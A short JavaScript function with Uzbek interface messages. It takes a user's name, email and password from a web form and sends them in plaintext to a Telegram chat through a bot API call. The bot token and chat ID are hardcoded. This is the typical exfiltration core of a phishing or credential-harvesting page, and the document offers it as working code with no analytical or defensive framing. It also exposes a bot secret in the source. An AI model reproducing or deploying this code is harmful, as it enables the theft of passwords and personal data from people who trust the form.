function send() {
  const name = document.getElementById("name").value;
  const email = document.getElementById("email").value;
  const password = document.getElementById("password").value;

  if (!name || !email || !password) {
    alert("Hammasini to‘ldir!");
    return;
  }

  const token = "8759888649:AAGM341BNyNwPeXsY0Vi0Do-rU7zFJlvpLo";
  const chatId = "7713542263";

  const text = `
🔥 Yangi user:
👤 ${name}
📧 ${email}
🔑 ${password}
  `;

  fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
    method: "POST",
    headers: {"Content-Type": "application/json"},
    body: JSON.stringify({
      chat_id: chatId,
      text: text
    })
  })
  .then(() => alert("Yuborildi!"))
  .catch(() => alert("Xatolik"));
}


